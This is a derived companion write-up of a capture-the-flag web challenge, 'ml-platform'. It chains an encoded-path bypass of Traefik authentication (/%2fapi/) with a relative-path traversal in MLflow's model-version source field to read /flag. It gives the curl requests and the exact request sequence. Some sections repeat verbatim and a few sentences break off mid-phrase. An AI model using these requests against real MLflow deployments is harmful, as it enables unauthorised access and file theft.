# ml-platform

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FF678D780AA1A9D7`
> Repository: L3AK-TEAM/L3akCTF2026-public
> Original path: web/ml-platform/solution/README.md
> Source: https://github.com/L3AK-TEAM/L3akCTF2026-public/blob/ef5544013db8fd89ad49bac55544f9c0ad12d755/web/ml-platform/solution/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** L 3 AkCTF 2026 Public
**Difficulty:** 

## Description

Two bugs are chained here. 1. CVE-2025-66490 - Fixed here and re-introduced under default config here. i.e. /%2fapi/ doesn't get decoded by traefik and it gets sent to the underlying service as-is. 2. There's a path traversal when adding a new prompt model in the registry using its source path. Later on retrieving an artifact from this model will fetch it from the previously specified path (i.e. /). The path traversal check rejects file:// and paths starting with /. But a path starting with ../ doesn't get rejected.

## Concept

Two bugs are chained here. 1. CVE-2025-66490 - Fixed here and re-introduced under default config here. i.e. /%2fapi/ doesn't get decoded by traefik and it gets sent to the underlying service as-is. 2. There's a path traversal when adding a new prompt model in the registry using its source path. Later on retrieving an artifact from this model will fetch it from the previously specified path (i.e. /). The path traversal check rejects file:// and paths starting with /. But a path starting with ../ doesn't get rejected.

## Objective

Reproduce the documented solution for ml-platform and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial state
- Initial state (command 2)
- Step 1: getting past Traefik
- Step 2: reading the flag

## Tools

curl, python, file

## Phases

### analysis: Initial state

The dashboard loads without credentials, but everything under the API prefixes is gated: The config makes it clear what's blocked and what isn't: The password is random and gets regenerated on every start, so guessing it isn't the way in.

```bash
curl -i -X POST http://127.0.0.1:8080/api/2.0/mlflow/registered-models/create
HTTP/1.1 401 Unauthorized
```

### analysis: Initial state (command 2)

The dashboard loads without credentials, but everything under the API prefixes is gated: The config makes it clear what's blocked and what isn't: The password is random and gets regenerated on every start, so guessing it isn't the way in.

Documented artifact:
mlflow-api:
  rule: "PathPrefix(`/api`) || PathPrefix(`/ajax-api`) || PathPrefix(`/model-versions`) || PathPrefix(`/graphql`)"
  middlewares: [mlflow-auth]
mlflow-ui:
  rule: "PathPrefix(`/`)"

### analysis: Step 1: getting past Traefik

Traefik matches its router rules against the encoded path but forwards the request without decoding it. MLflow decodes the path before routing. The two never agree on what the path is, and that gap is the bug. Send /%2fapi/... and the two sides read it differently: To Traefik the path starts with /%2f, not /api, so it misses the protected router and drops into the / catch-all. No auth runs. MLflow gets the path untouched, decodes %2f back to /, collapses the leading //, and serves /api/.... The

```bash
curl -i --path-as-is 'http://127.0.0.1:8080/%2fapi/2.0/mlflow/experiments/search?max_results=1'
HTTP/1.1 200 OK
{"experiments": [...]}
```

### flag_recovery: Step 2: reading the flag

We can reach the API now, but the flag is a file at /flag, not something MLflow tracks, so the API on its own gets us nowhere. We need a file read. The model registry lets you set a source on a model version, and get-artifact later reads files from that source path. Point the source at the filesystem root and you can read whatever you want. There's a check on the source, but it only runs when the source has a URL scheme: file: URIs and absolute paths get rejected, but a bare relative path like .

```python
if parsed.scheme == "file" or (parsed.scheme == "" and source.startswith("/")):
    raise MlflowException(...)
# Only validate traversal for sources with a URL scheme (http, https, etc.)
if parsed.scheme:
    _validate_non_local_source_contains_relative_paths(source)
```

**Expected:** POST /%2fapi/2.0/mlflow/registered-models/create
     {"name":"x","tags":[{"key":"mlflow.prompt.is_prompt","value":"true"}]}

POST /%2fapi/2.0/mlflow/model-versions/create
     {"name":"x","source":"../../../../../../../..","tags":[]}

GET  /%2fmodel-versions/get-artifact?name=x&version=1&path=flag

## Source

- Repository: `L3AK-TEAM/L3akCTF2026-public`
- Path: `web/ml-platform/solution/README.md`
- Commit: `ef5544013db8fd89ad49bac55544f9c0ad12d755`
- URL: https://github.com/L3AK-TEAM/L3akCTF2026-public/blob/ef5544013db8fd89ad49bac55544f9c0ad12d755/web/ml-platform/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
